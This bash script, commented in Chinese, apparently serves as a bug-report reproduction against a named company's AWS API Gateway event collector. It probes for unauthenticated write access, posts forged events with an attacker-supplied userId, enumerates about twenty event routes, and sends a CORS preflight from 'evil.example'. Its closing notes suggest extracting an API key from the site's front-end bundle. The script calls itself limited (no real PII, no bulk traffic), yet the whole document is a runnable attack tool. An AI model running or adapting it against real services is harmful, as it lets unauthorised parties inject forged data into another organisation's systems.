#!/usr/bin/env bash
# AWS API Gateway 事件采集网关 —— 无鉴权写入面判定与复现
# 用法: bash apigw_event_collector_unauth_write.sh https://events.gsudata.com
# 说明: 只做 200/{} 与 403 对照组验证，不发送真实 PII、不批量刷量。

set -u
BASE="${1:?usage: $0 https://events.<domain>}"
BASE="${BASE%/}"

echo "=== [0] 前置: 确认是 CloudFront + API Gateway 前端 ==="
curl -sS -o /dev/null -D - -H 'Content-Type: application/json' -d '{}' \
  "$BASE/v1/app-start-event" | sed -n '1,20p'

echo
echo "=== [1] 基线: 已知事件名匿名写入 (期望 200 / {} / X-Amz-Apigw-Id) ==="
curl -sS -D hdr1.txt -o body1.txt -H 'Content-Type: application/json' -d '{}' \
  "$BASE/v1/user-registered-event"
head -n 20 hdr1.txt
echo "body bytes: $(wc -c < body1.txt)  content: $(cat body1.txt)"

echo
echo "=== [2] 阴性对照 A: 未知事件名 (期望 403 Missing Authentication Token) ==="
curl -sS -D hdr2.txt -o body2.txt -H 'Content-Type: application/json' -d '{}' \
  "$BASE/v1/zzz-does-not-exist-event"
sed -n '1,10p' hdr2.txt
echo "body: $(cat body2.txt)"

echo
echo "=== [3] 阴性对照 B: 方法对照 (期望 403 / CloudFront 错误页) ==="
curl -sS -o /dev/null -w 'GET  /v1/user-registered-event -> %{http_code}\n' \
  "$BASE/v1/user-registered-event"
curl -sS -o /dev/null -X PUT -H 'Content-Type: application/json' -d '{}' \
  -w 'PUT  /v1/app-start-event        -> %{http_code}\n' "$BASE/v1/app-start-event"

echo
echo "=== [4] 伪造业务体 (假值, 用于证明可推进下游事件) ==="
curl -sS -o /dev/null -w 'POST fake user-registered-event -> %{http_code}\n' \
  -H 'Content-Type: application/json' \
  -d '{"eventId":"01JFAKEEVENT00000000000000","userId":"attacker-supplied","email":"a@b.c"}' \
  "$BASE/v1/user-registered-event"

echo
echo "=== [5] 批量枚举事件名 (全部应 200；任一 403 说明该路由未上线/需鉴权) ==="
for ev in \
  app-start-event click-event page-view-event article-read-event watch-event \
  search-event recommendation-click-event recommendation-impression-event \
  social-share-event social-follow-event survey-event booking-event \
  booking-cancel-event meeting-launch-event lobby-enter-event lobby-exit-event \
  notification-request-event push-notification-event partner-coupon-submitted-event \
  user-registered-event user-registration-rejected-account-exists-event ; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -H 'Content-Type: application/json' -d '{}' \
    "$BASE/v1/$ev")
  printf '%-52s %s\n' "$ev" "$code"
  sleep 0.3
done

echo
echo "=== [6] CORS 预检 (仅供记录, 不作为漏洞主证据) ==="
curl -sS -o /dev/null -D - -X OPTIONS \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type' \
  "$BASE/v1/app-start-event" | sed -n '1,15p'

echo
cat <<'EOF'
=== 判定 ===
成立: [1] 200 + body 恰为 {} + 有 X-Amz-Apigw-Id/ACAO:*，且 [2] 同刻 403 Missing Authentication Token。
不成立/需排查:
  - 所有路径都 200  -> catch-all 代理，不能证明路由存在（本条 [2] 就是用来排除它的）
  - 403 Invalid API Key -> 该 API 启用了 API Key 需求，需要从 bundle 里找 x-api-key
  - 403 Missing Authentication Token 但 body 长度不是 42 -> 可能被 WAF/自定义 authorizer 拦，非路由缺失
  - 200 但 body 不是 {} -> 后端有 schema 校验，仍算可达但伪造面变窄
  - 全程 502/504 或 CloudFront 错误页 -> 出口被代理劫持，加 --noproxy '*' 重试
EOF